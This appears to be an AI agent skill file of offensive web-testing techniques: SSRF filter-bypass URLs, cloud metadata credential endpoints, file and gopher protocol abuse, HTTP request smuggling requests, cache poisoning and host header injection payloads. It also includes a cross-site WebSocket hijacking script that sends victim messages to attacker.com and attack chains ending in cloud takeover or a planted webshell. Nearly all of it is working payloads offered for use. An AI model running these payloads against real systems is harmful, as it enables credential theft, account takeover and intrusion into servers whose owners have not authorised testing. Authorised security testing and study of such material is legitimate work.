---
name: ssrf-smuggling
author: Bulletdev
description: Server-side request forgery, HTTP request smuggling, cache poisoning, host header injection and WebSocket security - bypass techniques and validated payloads from AnarCry knowledge base.
---

# SSRF, Smuggling and Server-Side Request Manipulation

Use this skill when the target exposes any of: URL-fetching features (webhooks, imports, avatars, PDF generation, screenshots), HTTP proxies or CDNs, cache layers, password reset flows, or WebSocket endpoints.

**Reference files** in `references/` contain full payloads, CVE lists, HackerOne reports and remediation. Read them for deeper context on any section below.

---

## 1. Server-Side Request Forgery (SSRF)

**Ref:** `references/ssrf.md`

### SSRF When to test

- Any parameter accepting a URL: `url`, `uri`, `src`, `dest`, `callback`, `webhook`, `feed`, `image`, `avatar`, `import`, `preview`, `screenshot`, `pdf`, `export`, `proxy`, `fetch`, `load`, `html`, `u`
- Paths: `/api/fetch`, `/api/proxy`, `/api/image`, `/upload`, `/avatar`, `/webhook`, `/import`, `/preview`, `/screenshot`, `/render`, `/pdf`, `/graphql`
- File upload that processes SVG, XML, HLS/M3U8, or PDF/HTML rendering

### IP bypass techniques

```text
# Localhost variants
http://127.0.0.1       http://localhost        http://[::1]
http://127.1           http://0.0.0.0          http://[::ffff:127.0.0.1]

# Numeric encoding
http://2130706433                  # decimal
http://0177.0.0.1                  # octal
http://0x7f000001                  # hex
http://0x7f.0x0.0x0.0x1           # dotted hex

# Wildcard DNS
http://127.0.0.1.nip.io
http://127.0.0.1.sslip.io
http://localtest.me

# IPv6 mapped
http://[::ffff:7f00:1]
http://[0:0:0:0:0:ffff:127.0.0.1]

# NAT64 (bypasses IPv4-only filters)
http://[64:ff9b:1::127.0.0.1]/
http://[64:ff9b:1::169.254.169.254]/

# Unicode enclosed alphanumerics
http://①②⑦.⓪.⓪.①
```

### Authority confusion (allowlist bypass)

```text
http://evil.com@127.0.0.1
http://127.0.0.1#@evil.com
http://alvo.com@169.254.169.254/
http://127.0.0.1%00.evil.com
http://127.0.0.1///evil.com
```

### Cloud metadata endpoints

```text
# AWS IMDSv1
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# AWS ECS
http://169.254.170.2/v2/credentials/

# GCP (v1beta1 - no Metadata-Flavor header required)
http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01

# DigitalOcean / Hetzner / Oracle / OpenStack
http://169.254.169.254/metadata/v1/
http://169.254.169.254/hetzner/v1/metadata
http://169.254.169.254/opc/v1/instance/
```

### Protocol abuse

```text
file:///etc/passwd
file:///proc/self/environ
gopher://127.0.0.1:6379/_INFO
dict://127.0.0.1:11211/stat
jar:http://127.0.0.1!/           # Java
```

### Advanced vectors

- **SVG upload** - embed `<image xlink:href="http://169.254.169.254/..."/>` in SVG processed server-side (ImageMagick, librsvg)
- **FFmpeg/HLS** - upload M3U8 playlist with `concat:http://169.254.169.254/...`
- **PDF renderer** - inject `<iframe src="file:///etc/passwd">` or XHR to metadata in HTML-to-PDF (wkhtmltopdf, Puppeteer)
- **GraphQL** - mutations with `sourceUrl`, `webhookUrl`, `avatarUrl` fields
- **DNS rebinding** - domain with low TTL alternating between public IP (passes validation) and internal IP (hits metadata). Tools: rbndr.us, rebinder, singularity
- **Open redirect relay** - chain open redirect on allowed domain to pivot to internal targets

### SSRF Validation

1. Use OOB server (Collaborator, interact.sh) to confirm blind SSRF
2. Compare response timing/status between internal and external targets
3. For metadata: look for IAM role names, access keys, instance IDs in response
4. Port scan internal network by varying host/port and observing status/timing differences

---

## 2. HTTP Request Smuggling

**Ref:** `references/request_smuggling.md`

### Smuggling When to test

- Any target behind a proxy, CDN, or load balancer (Cloudflare, Akamai, Fastly, Nginx, HAProxy, Envoy)
- Look for: `Via`, `X-Cache`, `Server`, `X-Served-By` headers indicating multi-hop architecture
- Keep-alive connections (default in HTTP/1.1)

### Core variants

**CL.TE** - frontend uses Content-Length, backend uses Transfer-Encoding:

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

**TE.CL** - frontend uses Transfer-Encoding, backend uses Content-Length:

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

**TE.TE** - obfuscated Transfer-Encoding causes parser disagreement:

```text
Transfer-Encoding: chunked
Transfer-Encoding : chunked         # space before colon
Transfer-Encoding:\tchunked         # tab
Transfer-Encoding: xchunked
Transfer-Encoding: chunked, identity
Transfer-encoding: chunked          # lowercase
```

**CL.0** - server responds before consuming body; residual becomes next request:

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 34

GET /admin HTTP/1.1
Host: target.com
```

**H2.CL / H2.TE** - HTTP/2 frontend downgrades to HTTP/1.1:

```http
:method: POST
:path: /
:authority: target.com
content-length: 0
transfer-encoding: chunked

0

SMUGGLED
```

### Additional techniques

- **Duplicate Content-Length** - two CL headers with different values
- **Hop-by-hop TE removal** - `Connection: Transfer-Encoding` strips TE at proxy
- **h2c upgrade smuggling** - `Upgrade: h2c` bypasses HTTP/1.1 route restrictions
- **Pause-based desync** - send headers, delay body; proxy forwards headers, backend waits
- **Chunked parser differentials** - chunk extensions, malformed terminators, trailer boundary differences

### Detection methodology

1. Map architecture (CDN -> proxy -> backend)
2. Establish baseline response time
3. Send ambiguous CL+TE probes and measure timing deviation
4. Response counting: single request returning two HTTP responses = confirmed desync
5. Response queue shift: probe followed by normal request returns unexpected response

### Impact chains

- **Response queue poisoning** - steal other users' responses (session tokens, data)
- **Cache poisoning** - smuggled request poisons CDN cache
- **WAF bypass** - WAF sees one interpretation, backend processes another
- **Internal endpoint access** - smuggled Host header reaches internal virtual hosts

---

## 3. Web Cache Poisoning

**Ref:** `references/cache_poisoning.md`

### CachePoison When to test

- Target uses CDN or reverse proxy cache (check `X-Cache`, `Age`, `Cache-Control` headers)
- Application reflects header values in HTML/JS (links, canonical, scripts)

### Unkeyed header poisoning

```http
GET /?cb=1337 HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
```

Common unkeyed headers:

```text
X-Forwarded-Host         X-Forwarded-Scheme
X-Forwarded-Proto        X-Forwarded-Port
X-Forwarded-Prefix       X-Original-URL
X-Rewrite-URL            X-Host
X-Forwarded-Server       Forwarded: host=evil.com
```

### Fat GET

```http
GET /?cb=1 HTTP/1.1
Host: target.com
Content-Length: 38

utm_source=<script>alert(1)</script>
```

### Cache deception (steal authenticated responses)

```text
https://target.com/account/profile.css
https://target.com/account/profile.jpg
https://target.com/account/settings/..%2Fstatic/style.css
https://target.com/account%3B.css
```

### Parameter cloaking

```text
?cb=1&utm=evil
?cb=1%26utm=evil        # encoded ampersand
?cb=1;utm=evil          # semicolon delimiter
```

### CachePoison Validation

- Always use cache busters (`?cb=random`) during testing to avoid poisoning real entries
- Confirm cache stores response: repeat request, check `X-Cache: HIT`
- Verify reflected value appears in cached response body

---

## 4. Host Header Injection

**Ref:** `references/host_header_injection.md`

### HostHeader When to test

- Password reset flows, email link generation, OAuth callbacks
- Any URL construction using Host header

### Payloads

```http
# Direct override
Host: evil.com

# Forwarded headers
X-Forwarded-Host: evil.com
X-Forwarded-Server: evil.com
Forwarded: host=evil.com;proto=https
X-HTTP-Host-Override: evil.com

# Authority confusion
Host: target.com:443@evil.com
Host: evil.com#@target.com
Host: target.com%00.evil.com

# Duplicate Host
Host: target.com
Host: evil.com

# Absolute-form URI
GET https://evil.com/password/reset HTTP/1.1
Host: target.com
```

### Password reset poisoning

1. Trigger password reset for victim account
2. Inject `X-Forwarded-Host: attacker.com` in the reset request
3. Victim receives email with reset link pointing to `attacker.com`
4. Attacker captures the reset token from the incoming request

### Virtual host enumeration

- Try common internal hostnames: `admin`, `internal`, `staging`, `api`, `jenkins`, `grafana`
- Watch for different responses (200 vs 404) indicating hidden virtual hosts

---

## 5. WebSocket Security

**Ref:** `references/websocket_security.md`

### WebSocket When to test

- Endpoints: `/ws`, `/websocket`, `/socket.io`, `/sockjs`, `/hub`, `/signalr`, `/cable`, `/realtime`, `/stream`, `/events`, `/graphql`
- Status 101 (Switching Protocols) or 426 (Upgrade Required) responses

### Cross-Site WebSocket Hijacking (CSWSH)

Host on attacker domain while victim is logged into target:

```javascript
const ws = new WebSocket('wss://target.com/ws');
ws.onmessage = function(e) {
  fetch('https://attacker.com/log?d=' + encodeURIComponent(e.data));
};
ws.onopen = function() {
  ws.send(JSON.stringify({action: 'subscribe', channel: 'admin'}));
};
```

### Checks

- **Origin validation** - does the server accept connections from arbitrary origins?
- **Authentication** - can you connect without a session token or cookie?
- **Encryption** - is it ws:// (plaintext) or wss:// (TLS)?
- **Input sanitization** - are messages reflected in DOM without escaping? (XSS vector)
- **Rate limiting** - does the server handle message flooding gracefully?

### WebSocket as SSRF proxy

Endpoints that proxy WebSocket connections can reach internal services:

```text
GET /ws-proxy?target=ws://127.0.0.1:6379 HTTP/1.1
Upgrade: websocket
Connection: Upgrade
```

WebSocket protocol often bypasses HTTP-level SSRF protections.

---

## Attack Chaining

The techniques above are most powerful when combined:

1. **SSRF -> Cloud Takeover**: SSRF to metadata endpoint -> steal IAM credentials -> full cloud access
2. **Smuggling -> Cache Poisoning**: request desync -> poison CDN cache -> stored XSS for all users
3. **Host Header -> Account Takeover**: inject host in password reset -> steal token -> takeover
4. **Open Redirect -> SSRF**: find redirect on allowed domain -> chain to reach internal metadata
5. **SSRF -> Internal Services -> RCE**: SSRF to Redis via gopher -> plant webshell
6. **Smuggling -> WAF Bypass -> Injection**: desync to smuggle SQLi/XSS past WAF
7. **WebSocket -> SSRF**: ws proxy endpoint -> reach internal services bypassing HTTP protections

---

## Tools

- **Interactsh / Burp Collaborator** - OOB detection for blind SSRF
- **SSRFmap** - automated SSRF exploitation framework
- **Gopherus3** - gopher payload generator for Redis, MySQL, PostgreSQL, FastCGI, SMTP, MongoDB
- **HTTP Request Smuggler** (Burp extension) - smuggling detection
- **Turbo Intruder** - timing-based smuggling probes
- **h2cSmuggler** (Bishop Fox) - h2c upgrade smuggling
- **Param Miner** (Burp extension) - discover unkeyed headers for cache poisoning
